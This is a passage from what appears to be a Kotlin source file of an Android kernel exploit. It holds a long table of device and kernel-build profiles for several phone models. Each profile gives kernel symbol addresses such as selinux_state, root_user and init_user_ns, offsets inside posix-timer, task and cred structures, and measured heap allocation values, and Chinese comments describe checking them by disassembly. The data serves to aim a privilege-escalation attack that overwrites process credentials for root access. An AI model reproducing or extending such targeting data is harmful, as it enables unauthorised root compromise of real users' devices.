                timerSiteOffset = 0, credSiteLow21 = 0, taskAllocLow21 = 0,
                taskAllocBytes = 0x1440, credReq = 0xB8, credAlloc = 0xC0,
                tracePageGfpOff = 24,
            ),
        ),


        Profile(
            name = "g3306a328b7be (offsets-only)",
            prefix = "6.1.157-android14-11-g3306a328b7be-abogki",
            release = "6.1.157-android14-11-g3306a328b7be-abogki",
            models = emptyList(),
            // offsets-only：4 个 cred 锚点直取；结构偏移按 A157 变体
            symbols = mapOf(
                "root_user" to 0xffffffc00a0d09d8uL.toLong(),
                "init_user_ns" to 0xffffffc00a0d0748uL.toLong(),
                "init_ucounts" to 0xffffffc00a0d2268uL.toLong(),
                "init_groups" to 0xffffffc00a0d1cf8uL.toLong(),
            ),
            offsets = Offsets(
                itimerSize = 0x108, itimerNode = 0x78, itimerHead = 0x98, itimerElist = 0xA8,
                itimerFiring = 0xB8, itimerHandling = 0xC0,
                taskCred = 0x838, taskComm = 0x848,
                credSize = 0xb0, credUid = 0x4,
                credSecurity = 0x78, credUser = 0x80,
                credUserNs = 0x88, credUcounts = 0x90, credGroups = 0x98,
            ),
            measured = Measured(
                timerSiteOffset = 0, credSiteLow21 = 0, taskAllocLow21 = 0,
                taskAllocBytes = 0x12c0, credReq = 0xb0, credAlloc = 0xb0,
            ),
        ),

        Profile(
            name = "g77f76e323a02 (offsets-only)",
            prefix = "6.1.157-android14-11-g77f76e323a02-abogki",
            release = "6.1.157-android14-11-g77f76e323a02-abogki",
            models = emptyList(),
            // offsets-only：4 个 cred 锚点直取；结构偏移按 B157 变体
            symbols = mapOf(
                "root_user" to 0xffffffc00a212ba0uL.toLong(),
                "init_user_ns" to 0xffffffc00a212910uL.toLong(),
                "init_ucounts" to 0xffffffc00a214430uL.toLong(),
                "init_groups" to 0xffffffc00a213ec0uL.toLong(),
            ),
            offsets = Offsets(
                itimerSize = 0x118, itimerNode = 0x78, itimerHead = 0x98, itimerElist = 0xA8,
                itimerFiring = 0xB8, itimerHandling = 0xC0,
                taskCred = 0x840, taskComm = 0x850,
                credSize = 0xb0, credUid = 0x4,
                credSecurity = 0x78, credUser = 0x80,
                credUserNs = 0x88, credUcounts = 0x90, credGroups = 0x98,
            ),
            measured = Measured(
                timerSiteOffset = 0, credSiteLow21 = 0, taskAllocLow21 = 0,
                taskAllocBytes = 0x1300, credReq = 0xb0, credAlloc = 0xb0,
            ),
        ),

        Profile(
            name = "BVL-AN16 / 6.1.157-android14-11",
            prefix = "6.1.157-android14-11-g84ffa64b710b",
            release = "6.1.157-android14-11-g84ffa64b710b-abogki564062290-4k",
            models = listOf("BVL-AN16"),
            symbols = mapOf(
                "do_timer_create" to 0xFFFFFFC0084A8CD8uL.toLong(),
                "selinux_state" to 0xFFFFFFC00A84B3A8uL.toLong(),
                "panic_on_warn" to 0xFFFFFFC00A1EAE0CuL.toLong(),
                "root_user" to 0xFFFFFFC00A212BA0uL.toLong(),
                "init_user_ns" to 0xFFFFFFC00A212910uL.toLong(),
                "init_ucounts" to 0xFFFFFFC00A214430uL.toLong(),
                "init_groups" to 0xFFFFFFC00A213EC0uL.toLong(),
            ),
            offsets = Offsets(
                itimerSize = 0x118, itimerNode = 0x78,
                itimerHead = 0x98, itimerElist = 0xA8,
                itimerFiring = 0xB8, itimerHandling = 0xC0,
                taskCred = 0x840, taskComm = 0x850,
                credSize = 0xB0, credUid = 0x4,
                credSecurity = 0x78, credUser = 0x80,
                credUserNs = 0x88, credUcounts = 0x90,
                credGroups = 0x98,
            ),
            measured = Measured(
                timerSiteOffset = 0xB8,
                credSiteLow21 = 0x4B790,
                taskAllocLow21 = 0x103D58,
                taskAllocBytes = 0x1300,
                credReq = 0xB0,
                credAlloc = 0xB0,
            ),
        ),

        Profile(
            name = "g40b1fd119d9b (offsets-only)",
            prefix = "6.1.128-android14-11-g40b1fd119d9b-abogki",
            release = "6.1.128-android14-11-g40b1fd119d9b-abogki",
            models = emptyList(),
            // offsets-only：4 个 cred 锚点直取；结构偏移按 A128 变体
            symbols = mapOf(
                "root_user" to 0xffffffc00a1f2c20uL.toLong(),
                "init_user_ns" to 0xffffffc00a1f2990uL.toLong(),
                "init_ucounts" to 0xffffffc00a1f44b0uL.toLong(),
                "init_groups" to 0xffffffc00a1f3f40uL.toLong(),
            ),
            offsets = Offsets(
                itimerSize = 0x118, itimerNode = 0x78, itimerHead = 0x98, itimerElist = 0xA8,
                itimerFiring = 0xB8, itimerHandling = 0xC0,
                taskCred = 0x840, taskComm = 0x850,
                credSize = 0xb0, credUid = 0x4,
                credSecurity = 0x78, credUser = 0x80,
                credUserNs = 0x88, credUcounts = 0x90, credGroups = 0x98,
            ),
            measured = Measured(
                timerSiteOffset = 0, credSiteLow21 = 0, taskAllocLow21 = 0,
                taskAllocBytes = 0x1300, credReq = 0xb0, credAlloc = 0xb0,
            ),
        ),

        Profile(
            name = "g54d40b4fb287 (offsets-only)",
            prefix = "6.1.99-android14-11-g54d40b4fb287-abogki",
            release = "6.1.99-android14-11-g54d40b4fb287-abogki",
            models = emptyList(),
            // offsets-only：4 个 cred 锚点直取；结构偏移按 A157 变体
            symbols = mapOf(
                "root_user" to 0xffffffc00a0b01d8uL.toLong(),
                "init_user_ns" to 0xffffffc00a0aff48uL.toLong(),
                "init_ucounts" to 0xffffffc00a0b1a68uL.toLong(),
                "init_groups" to 0xffffffc00a0b14f8uL.toLong(),
            ),
            offsets = Offsets(
                itimerSize = 0x108, itimerNode = 0x78, itimerHead = 0x98, itimerElist = 0xA8,
                itimerFiring = 0xB8, itimerHandling = 0xC0,
                taskCred = 0x838, taskComm = 0x848,
                credSize = 0xb0, credUid = 0x4,
                credSecurity = 0x78, credUser = 0x80,
                credUserNs = 0x88, credUcounts = 0x90, credGroups = 0x98,
            ),
            measured = Measured(
                timerSiteOffset = 0, credSiteLow21 = 0, taskAllocLow21 = 0,
                taskAllocBytes = 0x12c0, credReq = 0xb0, credAlloc = 0xb0,
            ),
        ),

        Profile(
            name = "g5859fbdba8c (offsets-only)",
            prefix = "6.1.99-android14-11-g5859fbdba8c-abogki",
            release = "6.1.99-android14-11-g5859fbdba8c-abogki",
            models = emptyList(),
            // offsets-only：4 个 cred 锚点直取；结构偏移按 A157 变体
            symbols = mapOf(
                "root_user" to 0xffffffc00a0b01d8uL.toLong(),
                "init_user_ns" to 0xffffffc00a0aff48uL.toLong(),
                "init_ucounts" to 0xffffffc00a0b1a68uL.toLong(),
                "init_groups" to 0xffffffc00a0b14f8uL.toLong(),
            ),
            offsets = Offsets(
                itimerSize = 0x108, itimerNode = 0x78, itimerHead = 0x98, itimerElist = 0xA8,
                itimerFiring = 0xB8, itimerHandling = 0xC0,
                taskCred = 0x838, taskComm = 0x848,
                credSize = 0xb0, credUid = 0x4,
                credSecurity = 0x78, credUser = 0x80,
                credUserNs = 0x88, credUcounts = 0x90, credGroups = 0x98,
            ),
            measured = Measured(
                timerSiteOffset = 0, credSiteLow21 = 0, taskAllocLow21 = 0,
                taskAllocBytes = 0x12c0, credReq = 0xb0, credAlloc = 0xb0,
            ),
        ),

        Profile(
            name = "gce84935796c9 (offsets-only)",
            prefix = "6.1.99-android14-11-gce84935796c9-abogki",
            release = "6.1.99-android14-11-gce84935796c9-abogki",
            models = emptyList(),
            // offsets-only：4 个 cred 锚点直取；结构偏移按 B157 变体
            symbols = mapOf(
                "root_user" to 0xffffffc00a1e2420uL.toLong(),
                "init_user_ns" to 0xffffffc00a1e2190uL.toLong(),
                "init_ucounts" to 0xffffffc00a1e3cb0uL.toLong(),
                "init_groups" to 0xffffffc00a1e3740uL.toLong(),
            ),
            offsets = Offsets(
                itimerSize = 0x118, itimerNode = 0x78, itimerHead = 0x98, itimerElist = 0xA8,
                itimerFiring = 0xB8, itimerHandling = 0xC0,
                taskCred = 0x840, taskComm = 0x850,
                credSize = 0xb0, credUid = 0x4,
                credSecurity = 0x78, credUser = 0x80,
                credUserNs = 0x88, credUcounts = 0x90, credGroups = 0x98,
            ),
            measured = Measured(
                timerSiteOffset = 0, credSiteLow21 = 0, taskAllocLow21 = 0,
                taskAllocBytes = 0x1300, credReq = 0xb0, credAlloc = 0xb0,
            ),
        ),

        Profile(
            name = "ge9da27488f45 (offsets-only)",
            prefix = "6.1.99-android14-11-ge9da27488f45-abogki",
            release = "6.1.99-android14-11-ge9da27488f45-abogki",
            models = emptyList(),
            // offsets-only：4 个 cred 锚点直取；结构偏移按 A157 变体
            symbols = mapOf(
                "root_user" to 0xffffffc00a0b0998uL.toLong(),
                "init_user_ns" to 0xffffffc00a0b0708uL.toLong(),
                "init_ucounts" to 0xffffffc00a0b2228uL.toLong(),
                "init_groups" to 0xffffffc00a0b1cb8uL.toLong(),
            ),
            offsets = Offsets(
                itimerSize = 0x108, itimerNode = 0x78, itimerHead = 0x98, itimerElist = 0xA8,
                itimerFiring = 0xB8, itimerHandling = 0xC0,
                taskCred = 0x838, taskComm = 0x848,
                credSize = 0xb0, credUid = 0x4,
                credSecurity = 0x78, credUser = 0x80,
                credUserNs = 0x88, credUcounts = 0x90, credGroups = 0x98,
            ),
            measured = Measured(
                timerSiteOffset = 0, credSiteLow21 = 0, taskAllocLow21 = 0,
                taskAllocBytes = 0x12c0, credReq = 0xb0, credAlloc = 0xb0,
            ),
        ),

        Profile(
            name = "g6484937db664 (offsets-only)",
            prefix = "6.6.58-android15-8-g6484937db664-abogki",
            release = "6.6.58-android15-8-g6484937db664-abogki",
            models = emptyList(),
            // offsets-only：4 个 cred 锚点直取；结构偏移按 A66 变体
            symbols = mapOf(
                "root_user" to 0xffffffc08216f1e0uL.toLong(),
                "init_user_ns" to 0xffffffc08216ef50uL.toLong(),
                "init_ucounts" to 0xffffffc082170cb0uL.toLong(),
                "init_groups" to 0xffffffc082170740uL.toLong(),
            ),
            offsets = Offsets(
                itimerSize = 0x108, itimerNode = 0x78, itimerHead = 0x98, itimerElist = 0xA8,
                itimerFiring = 0xB8, itimerHandling = 0xC0,
                taskCred = 0x820, taskComm = 0x830,
                credSize = 0xb8, credUid = 0x8,
                credSecurity = 0x80, credUser = 0x88,
                credUserNs = 0x90, credUcounts = 0x98, credGroups = 0xA0,
            ),
            measured = Measured(
                timerSiteOffset = 0, credSiteLow21 = 0, taskAllocLow21 = 0,
                taskAllocBytes = 0x12c0, credReq = 0xb8, credAlloc = 0xb8,
            ),
        ),

        Profile(
            name = "ABR-AN80 / 6.12.38-android16",
            prefix = "6.12.38-android16-5-g4b3671e1f5b7-abogki460618149-4k",
            models = listOf("ABR-AN80"),
            release = "6.12.38-android16-5-g4b3671e1f5b7-abogki460618149-4k",
            symbols = mapOf(
                "do_timer_create" to 0xFFFFFFC080D84204uL.toLong(),
                "selinux_state" to 0xFFFFFFC0826663C8uL.toLong(),
                "panic_on_warn" to 0L,
                "root_user" to 0xFFFFFFC0824017E0uL.toLong(),
                "init_user_ns" to 0xFFFFFFC082401568uL.toLong(),
                "init_ucounts" to 0xFFFFFFC082403178uL.toLong(),
                "init_groups" to 0xFFFFFFC082402CA8uL.toLong(),
            ),
            offsets = Offsets(
                itimerSize = 0x100, itimerNode = 0x78, itimerHead = 0x98, itimerElist = 0xA8,
                itimerFiring = 0xB8, itimerHandling = 0xC0,
                taskCred = 0x900, taskComm = 0x910,
                credSize = 0xB8, credUid = 0x8,
                credSecurity = 0x80, credUser = 0x88,
                credUserNs = 0x90, credUcounts = 0x98, credGroups = 0xA0,
            ),
            measured = Measured(
                timerSiteOffset = 0xAC,
                credSiteLow21 = 0x18B714,
                taskAllocLow21 = 0x193C84,
                taskAllocBytes = 0x1440,
                credReq = 0xB8,
                credAlloc = 0xC0,
                tracePageGfpOff = 24,
            ),
        ),


        // kallsyms（legacy 布局，197474 条），逐条用 capstone 复核过函数头/数据布局；
        // taskCred=0x750 / taskComm=0x760 由 commit_creds(0x83f624: ldr x19,[x21,#0x748]
        // / ldr x8,[x21,#0x750])、override_creds(0x861b6f8: stlr x8,[x9,#0x750])、
        // __set_task_comm(0x82a3650: strscpy(tsk+0x760,...,16)) 三处交叉确证，与 5.15.180
        // 样板的 0x798/0x7A8 不同；cred 尾部 0x78/0x80/0x88/0x90/0x98 由
        // security_cred_free(0x8c539cc: ldr x0,[x0,#0x78]) 与 put_cred_rcu
        // (cred->rcu 在 cred+0xA0 → size 0xB0) 印证。

        Profile(
            name = "ABR-N33 / 6.12.30-android16",
            prefix = "6.12.30-android16-5-ge3b2afa06218-ab14377253-4k",
            models = listOf("ABR-N33"),
            release = "6.12.30-android16-5-ge3b2afa06218-ab14377253-4k",
            symbols = mapOf(
                "do_timer_create" to 0xFFFFFFC0801E1A58uL.toLong(),
                "selinux_state" to 0xFFFFFFC0826784B8uL.toLong(),
                "panic_on_warn" to 0L,
                "root_user" to 0xFFFFFFC0824117A0uL.toLong(),
                "init_user_ns" to 0xFFFFFFC082411528uL.toLong(),
                "init_ucounts" to 0xFFFFFFC082413138uL.toLong(),
                "init_groups" to 0xFFFFFFC082412C68uL.toLong(),
            ),
            offsets = Offsets(
                itimerSize = 0x100, itimerNode = 0x78, itimerHead = 0x98, itimerElist = 0xA8,
                itimerFiring = 0xB8, itimerHandling = 0xC0,
                taskCred = 0x900, taskComm = 0x910,
                credSize = 0xB8, credUid = 0x8,
                credSecurity = 0x80, credUser = 0x88,
                credUserNs = 0x90, credUcounts = 0x98, credGroups = 0xA0,
            ),
            measured = Measured(
                timerSiteOffset = 0xAC,
                credSiteLow21 = 0x10D424,
                taskAllocLow21 = 0xD0960,
                taskAllocBytes = 0x1440,
                credReq = 0xB8,
                credAlloc = 0xC0,
                tracePageGfpOff = 24,
            ),
        ),

        Profile(
            name = "AMG-AN00 / 6.1.99-android14",
            prefix = "6.1.99-android14-11-g5859fbdbad8c",
            models = listOf("AMG-AN00"),
            release = "6.1.99-android14-11-g5859fbdbad8c",
            symbols = mapOf(
                "do_timer_create" to 0xFFFFFFC00838972CuL.toLong(),
                "selinux_state" to 0xFFFFFFC00A6D89D0uL.toLong(),
                "panic_on_warn" to 0L,
                "root_user" to 0xFFFFFFC00A0B01D8uL.toLong(),
                "init_user_ns" to 0xFFFFFFC00A0AFF48uL.toLong(),
                "init_ucounts" to 0xFFFFFFC00A0B1A68uL.toLong(),
                "init_groups" to 0xFFFFFFC00A0B14F8uL.toLong(),
            ),
            offsets = Offsets(
                itimerSize = 0x108, itimerNode = 0x78, itimerHead = 0x98, itimerElist = 0xA8,
                itimerFiring = 0xB8, itimerHandling = 0xC0,
                taskCred = 0x838, taskComm = 0x848,
                credSize = 0xB0, credUid = 0x4,
                credSecurity = 0x78, credUser = 0x80,
                credUserNs = 0x88, credUcounts = 0x90, credGroups = 0x98,
            ),
            measured = Measured(
                timerSiteOffset = 0x94,
                credSiteLow21 = 0x1003E4,
                taskAllocLow21 = 0x7EBF4,
                taskAllocBytes = 0x12C0,
                credReq = 0xB0,
                credAlloc = 0xC0,
            ),
        ),





        Profile(
            name = "AMP-AN10 / 6.1.128-android14 · 286b85f",
            prefix = "6.1.128-android14-11-g286b85f34ae5",
            models = listOf("AMP-AN10"),
            release = "6.1.128-android14-11-g286b85f34ae5",
            symbols = mapOf(
                "do_timer_create" to 0xFFFFFFC008381ED8uL.toLong(),
                "selinux_state" to 0xFFFFFFC00A6DA9B0uL.toLong(),
                "panic_on_warn" to 0L,
                "root_user" to 0xFFFFFFC00A0B0998uL.toLong(),
                "init_user_ns" to 0xFFFFFFC00A0B0708uL.toLong(),
                "init_ucounts" to 0xFFFFFFC00A0B2228uL.toLong(),
                "init_groups" to 0xFFFFFFC00A0B1CB8uL.toLong(),
            ),
            offsets = Offsets(
                itimerSize = 0x108, itimerNode = 0x78, itimerHead = 0x98, itimerElist = 0xA8,
                itimerFiring = 0xB8, itimerHandling = 0xC0,
                taskCred = 0x838, taskComm = 0x848,
                credSize = 0xB0, credUid = 0x4,
                credSecurity = 0x78, credUser = 0x80,
                credUserNs = 0x88, credUcounts = 0x90, credGroups = 0x98,
            ),
            measured = Measured(
                timerSiteOffset = 0x94,
                credSiteLow21 = 0x95FFC,
                taskAllocLow21 = 0xB88B0,
                taskAllocBytes = 0x12C0,
                credReq = 0xB0,
                credAlloc = 0xC0,
            ),
        ),

        Profile(
            name = "AMP-AN10 / 6.1.128-android14 · bfe6fb3",
            prefix = "6.1.128-android14-11-gbfe6fb35bc83",
            models = listOf("AMP-AN10"),
            release = "6.1.128-android14-11-gbfe6fb35bc83",
            symbols = mapOf(
                "do_timer_create" to 0xFFFFFFC008381ED8uL.toLong(),
                "selinux_state" to 0xFFFFFFC00A6DA9B0uL.toLong(),
                "panic_on_warn" to 0L,
                "root_user" to 0xFFFFFFC00A0B0998uL.toLong(),
                "init_user_ns" to 0xFFFFFFC00A0B0708uL.toLong(),
                "init_ucounts" to 0xFFFFFFC00A0B2228uL.toLong(),
                "init_groups" to 0xFFFFFFC00A0B1CB8uL.toLong(),
            ),
            offsets = Offsets(
                itimerSize = 0x108, itimerNode = 0x78, itimerHead = 0x98, itimerElist = 0xA8,
                itimerFiring = 0xB8, itimerHandling = 0xC0,
                taskCred = 0x838, taskComm = 0x848,
                credSize = 0xB0, credUid = 0x4,
                credSecurity = 0x78, credUser = 0x80,
                credUserNs = 0x88, credUcounts = 0x90, credGroups = 0x98,
            ),
            measured = Measured(
                timerSiteOffset = 0x94,
                credSiteLow21 = 0x95FFC,
                taskAllocLow21 = 0xB88B0,
                taskAllocBytes = 0x12C0,
                credReq = 0xB0,
                credAlloc = 0xC0,
            ),
        ),

        Profile(
            name = "AMP-AN10 / 6.1.128-android14 · 0741060",
            prefix = "6.1.128-android14-11-g07410607dc1c",
            models = listOf("AMP-AN10"),
            release = "6.1.128-android14-11-g07410607dc1c",
            symbols = mapOf(
                "do_timer_create" to 0xFFFFFFC0083819CCuL.toLong(),
                "selinux_state" to 0xFFFFFFC00A6DA9B0uL.toLong(),
                "panic_on_warn" to 0L,
                "root_user" to 0xFFFFFFC00A0B0998uL.toLong(),
                "init_user_ns" to 0xFFFFFFC00A0B0708uL.toLong(),
                "init_ucounts" to 0xFFFFFFC00A0B2228uL.toLong(),
                "init_groups" to 0xFFFFFFC00A0B1CB8uL.toLong(),
            ),
            offsets = Offsets(
                itimerSize = 0x108, itimerNode = 0x78, itimerHead = 0x98, itimerElist = 0xA8,
                itimerFiring = 0xB8, itimerHandling = 0xC0,
                taskCred = 0x838, taskComm = 0x848,
                credSize = 0xB0, credUid = 0x4,
                credSecurity = 0x78, credUser = 0x80,
                credUserNs = 0x88, credUcounts = 0x90, credGroups = 0x98,
            ),
            measured = Measured(
                timerSiteOffset = 0x94,
                credSiteLow21 = 0x95FFC,
                taskAllocLow21 = 0xB88B0,
                taskAllocBytes = 0x12C0,
                credReq = 0xB0,
                credAlloc = 0xC0,
            ),
        ),

        Profile(
            name = "AMP-AN10 / 6.1.128-android14 · faedf8d",
            prefix = "6.1.128-android14-11-gfaedf8de5b24",
            models = listOf("AMP-AN10"),
            release = "6.1.128-android14-11-gfaedf8de5b24",
            symbols = mapOf(
                "do_timer_create" to 0xFFFFFFC008381D50uL.toLong(),
                "selinux_state" to 0xFFFFFFC00A6DA9B0uL.toLong(),
                "panic_on_warn" to 0L,
                "root_user" to 0xFFFFFFC00A0B0998uL.toLong(),
                "init_user_ns" to 0xFFFFFFC00A0B0708uL.toLong(),
                "init_ucounts" to 0xFFFFFFC00A0B2228uL.toLong(),
                "init_groups" to 0xFFFFFFC00A0B1CB8uL.toLong(),
            ),
            offsets = Offsets(
                itimerSize = 0x108, itimerNode = 0x78, itimerHead = 0x98, itimerElist = 0xA8,
                itimerFiring = 0xB8, itimerHandling = 0xC0,
                taskCred = 0x838, taskComm = 0x848,
                credSize = 0xB0, credUid = 0x4,
                credSecurity = 0x78, credUser = 0x80,
                credUserNs = 0x88, credUcounts = 0x90, credGroups = 0x98,
            ),
            measured = Measured(
                timerSiteOffset = 0x94,
                credSiteLow21 = 0x95FFC,
                taskAllocLow21 = 0xB88B0,
                taskAllocBytes = 0x12C0,
                credReq = 0xB0,
                credAlloc = 0xC0,
            ),
        ),

        Profile(
            name = "BKQ-LGRP1 / 6.12.23-android16",
            prefix = "6.12.23-android16-5-g52ffb60eb2fc-abogki436399202-4k",
            models = listOf("BKQ-LGRP1"),
            release = "6.12.23-android16-5-g52ffb60eb2fc-abogki436399202-4k",
            symbols = mapOf(
                "do_timer_create" to 0xFFFFFFC080D46384uL.toLong(),
                "selinux_state" to 0xFFFFFFC082655570uL.toLong(),
                "panic_on_warn" to 0L,
                "root_user" to 0xFFFFFFC0823F15D8uL.toLong(),
                "init_user_ns" to 0xFFFFFFC0823F1360uL.toLong(),
                "init_ucounts" to 0xFFFFFFC0823F2F70uL.toLong(),
                "init_groups" to 0xFFFFFFC0823F2AA0uL.toLong(),
            ),
            offsets = Offsets(
                itimerSize = 0x100, itimerNode = 0x78, itimerHead = 0x98, itimerElist = 0xA8,
                itimerFiring = 0xB8, itimerHandling = 0xC0,
                taskCred = 0x900, taskComm = 0x910,
                credSize = 0xB8, credUid = 0x8,
                credSecurity = 0x80, credUser = 0x88,
                credUserNs = 0x90, credUcounts = 0x98, credGroups = 0xA0,
            ),
            measured = Measured(
                timerSiteOffset = 0xAC,
                credSiteLow21 = 0xE0298,
                taskAllocLow21 = 0x3A16C,
                taskAllocBytes = 0x1440,
                credReq = 0xB8,
                credAlloc = 0xC0,
                tracePageGfpOff = 24,
            ),
        ),

        Profile(
            name = "BKQ-N49 / 6.12.23-android16 · a5f232d",
            prefix = "6.12.23-android16-5-ga5f232d1ead0-ab14083253-4k",
            models = listOf("BKQ-N49"),
            release = "6.12.23-android16-5-ga5f232d1ead0-ab14083253-4k",
            symbols = mapOf(
                "do_timer_create" to 0xFFFFFFC0801DF884uL.toLong(),
                "selinux_state" to 0xFFFFFFC0826684F0uL.toLong(),
                "panic_on_warn" to 0L,
                "root_user" to 0xFFFFFFC082401598uL.toLong(),
                "init_user_ns" to 0xFFFFFFC082401320uL.toLong(),
                "init_ucounts" to 0xFFFFFFC082402F30uL.toLong(),
                "init_groups" to 0xFFFFFFC082402A60uL.toLong(),
            ),
            offsets = Offsets(
                itimerSize = 0x100, itimerNode = 0x78, itimerHead = 0x98, itimerElist = 0xA8,
                itimerFiring = 0xB8, itimerHandling = 0xC0,
                taskCred = 0x900, taskComm = 0x910,
                credSize = 0xB8, credUid = 0x8,
                credSecurity = 0x80, credUser = 0x88,
                credUserNs = 0x90, credUcounts = 0x98, credGroups = 0xA0,
            ),
            measured = Measured(
                timerSiteOffset = 0xAC,
                credSiteLow21 = 0x10BBC8,
                taskAllocLow21 = 0xCF10C,
                taskAllocBytes = 0x1440,
                credReq = 0xB8,
                credAlloc = 0xC0,
                tracePageGfpOff = 24,
            ),
        ),

        Profile(
            name = "BKQ-N49 / 6.12.38-android16 · 0de425e",
            prefix = "6.12.38-android16-5-g0de425e73a77-ab14804637-4k",
            models = listOf("BKQ-N49"),
            release = "6.12.38-android16-5-g0de425e73a77-ab14804637-4k",
            symbols = mapOf(
                "do_timer_create" to 0xFFFFFFC0801E1DF0uL.toLong(),
                "selinux_state" to 0xFFFFFFC082678308uL.toLong(),
                "panic_on_warn" to 0L,
                "root_user" to 0xFFFFFFC0824117A0uL.toLong(),
                "init_user_ns" to 0xFFFFFFC082411528uL.toLong(),
                "init_ucounts" to 0xFFFFFFC082413138uL.toLong(),
                "init_groups" to 0xFFFFFFC082412C68uL.toLong(),
            ),
            offsets = Offsets(
                itimerSize = 0x100, itimerNode = 0x78, itimerHead = 0x98, itimerElist = 0xA8,
                itimerFiring = 0xB8, itimerHandling = 0xC0,
                taskCred = 0x900, taskComm = 0x910,
                credSize = 0xB8, credUid = 0x8,
                credSecurity = 0x80, credUser = 0x88,
                credUserNs = 0x90, credUcounts = 0x98, credGroups = 0xA0,
            ),
            measured = Measured(
                timerSiteOffset = 0xAC,
                credSiteLow21 = 0x10D4F4,
                taskAllocLow21 = 0xD090C,
                taskAllocBytes = 0x1440,
                credReq = 0xB8,
                credAlloc = 0xC0,
                tracePageGfpOff = 24,
            ),
        ),

        Profile(
            name = "BKQ-N49 / 6.12.23-android16 · 13404bb",
            prefix = "6.12.23-android16-5-g13404bb4d51d-ab14275538-4k",
            models = listOf("BKQ-N49"),
            release = "6.12.23-android16-5-g13404bb4d51d-ab14275538-4k",
            symbols = mapOf(
                "do_timer_create" to 0xFFFFFFC0801DF884uL.toLong(),
                "selinux_state" to 0xFFFFFFC0826684F0uL.toLong(),
                "panic_on_warn" to 0L,
                "root_user" to 0xFFFFFFC082401598uL.toLong(),
                "init_user_ns" to 0xFFFFFFC082401320uL.toLong(),
                "init_ucounts" to 0xFFFFFFC082402F30uL.toLong(),
                "init_groups" to 0xFFFFFFC082402A60uL.toLong(),
            ),
            offsets = Offsets(
                itimerSize = 0x100, itimerNode = 0x78, itimerHead = 0x98, itimerElist = 0xA8,
                itimerFiring = 0xB8, itimerHandling = 0xC0,
                taskCred = 0x900, taskComm = 0x910,
                credSize = 0xB8, credUid = 0x8,
                credSecurity = 0x80, credUser = 0x88,
                credUserNs = 0x90, credUcounts = 0x98, credGroups = 0xA0,
            ),
            measured = Measured(
                timerSiteOffset = 0xAC,
                credSiteLow21 = 0x10BBC8,
                taskAllocLow21 = 0xCF10C,
                taskAllocBytes = 0x1440,
                credReq = 0xB8,
                credAlloc = 0xC0,
                tracePageGfpOff = 24,
            ),
        ),

        Profile(
            name = "BKQ-N49 / 6.12.38-android16 · f69ca77",
            prefix = "6.12.38-android16-5-gf69ca77783f8-ab14605663-4k",
            models = listOf("BKQ-N49"),
            release = "6.12.38-android16-5-gf69ca77783f8-ab14605663-4k",
            symbols = mapOf(
                "do_timer_create" to 0xFFFFFFC0801E1DF0uL.toLong(),
                "selinux_state" to 0xFFFFFFC082678308uL.toLong(),
                "panic_on_warn" to 0L,
                "root_user" to 0xFFFFFFC0824117A0uL.toLong(),
                "init_user_ns" to 0xFFFFFFC082411528uL.toLong(),
                "init_ucounts" to 0xFFFFFFC082413138uL.toLong(),
                "init_groups" to 0xFFFFFFC082412C68uL.toLong(),
            ),
            offsets = Offsets(
                itimerSize = 0x100, itimerNode = 0x78, itimerHead = 0x98, itimerElist = 0xA8,
                itimerFiring = 0xB8, itimerHandling = 0xC0,
                taskCred = 0x900, taskComm = 0x910,
                credSize = 0xB8, credUid = 0x8,
                credSecurity = 0x80, credUser = 0x88,
                credUserNs = 0x90, credUcounts = 0x98, credGroups = 0xA0,
            ),
            measured = Measured(
                timerSiteOffset = 0xAC,
                credSiteLow21 = 0x10D4F4,
                taskAllocLow21 = 0xD090C,
                taskAllocBytes = 0x1440,
                credReq = 0xB8,
                credAlloc = 0xC0,
                tracePageGfpOff = 24,
            ),
        ),

        Profile(
            name = "BKQ-N49 / 6.12.38-android16 · d01bd4b",
            prefix = "6.12.38-android16-5-gd01bd4be3dda-ab14423277-4k",
            models = listOf("BKQ-N49"),
            release = "6.12.38-android16-5-gd01bd4be3dda-ab14423277-4k",
            symbols = mapOf(
                "do_timer_create" to 0xFFFFFFC0801E1DF0uL.toLong(),
                "selinux_state" to 0xFFFFFFC082678308uL.toLong(),
                "panic_on_warn" to 0L,
                "root_user" to 0xFFFFFFC0824117A0uL.toLong(),
                "init_user_ns" to 0xFFFFFFC082411528uL.toLong(),
                "init_ucounts" to 0xFFFFFFC082413138uL.toLong(),
                "init_groups" to 0xFFFFFFC082412C68uL.toLong(),
            ),
            offsets = Offsets(
                itimerSize = 0x100, itimerNode = 0x78, itimerHead = 0x98, itimerElist = 0xA8,
                itimerFiring = 0xB8, itimerHandling = 0xC0,
                taskCred = 0x900, taskComm = 0x910,
                credSize = 0xB8, credUid = 0x8,
                credSecurity = 0x80, credUser = 0x88,
                credUserNs = 0x90, credUcounts = 0x98, credGroups = 0xA0,
            ),
            measured = Measured(
                timerSiteOffset = 0xAC,
                credSiteLow21 = 0x10D4F4,
                taskAllocLow21 = 0xD090C,
                taskAllocBytes = 0x1440,
                credReq = 0xB8,
                credAlloc = 0xC0,
                tracePageGfpOff = 24,
            ),
        ),

        Profile(
            name = "BRM-AN00 / 6.18.21-android17",
            prefix = "6.18.21-android17-5-ge186062ea75f-abogki564062290-4k",
            models = listOf("BRM-AN00"),
            release = "6.18.21-android17-5-ge186062ea75f-abogki564062290-4k",
            symbols = mapOf(
                "do_timer_create" to 0xFFFFFFC0803E1F18uL.toLong(),
                "selinux_state" to 0xFFFFFFC08299A6F0uL.toLong(),
                "panic_on_warn" to 0L,
                "root_user" to 0xFFFFFFC082711390uL.toLong(),
                "init_user_ns" to 0xFFFFFFC0827110E0uL.toLong(),
                "init_ucounts" to 0xFFFFFFC082712F08uL.toLong(),
                "init_groups" to 0xFFFFFFC082712A48uL.toLong(),
            ),
            offsets = Offsets(
                itimerSize = 0x180, itimerNode = 0xE0, itimerHead = 0x100, itimerElist = 0x110,
                itimerFiring = 0x120, itimerHandling = 0x128,
                taskCred = 0x908, taskComm = 0x918,
                credSize = 0xB8, credUid = 0x8,
                credSecurity = 0x80, credUser = 0x88,
                credUserNs = 0x90, credUcounts = 0x98, credGroups = 0xA0,
            ),
            measured = Measured(
                timerSiteOffset = 0xB8,
                credSiteLow21 = 0x14CD90,
                taskAllocLow21 = 0x21574,
                taskAllocBytes = 0x1280,
                credReq = 0xB8,
                credAlloc = 0xC0,
            ),
        ),

        Profile(
            name = "BSN-AN10 / 6.12.58-android16",
            prefix = "6.12.58-android16-6-g1439620c9496-abogki524512671-4k",
            models = listOf("BSN-AN10"),
            release = "6.12.58-android16-6-g1439620c9496-abogki524512671-4k",
            symbols = mapOf(
                "do_timer_create" to 0xFFFFFFC08051993CuL.toLong(),
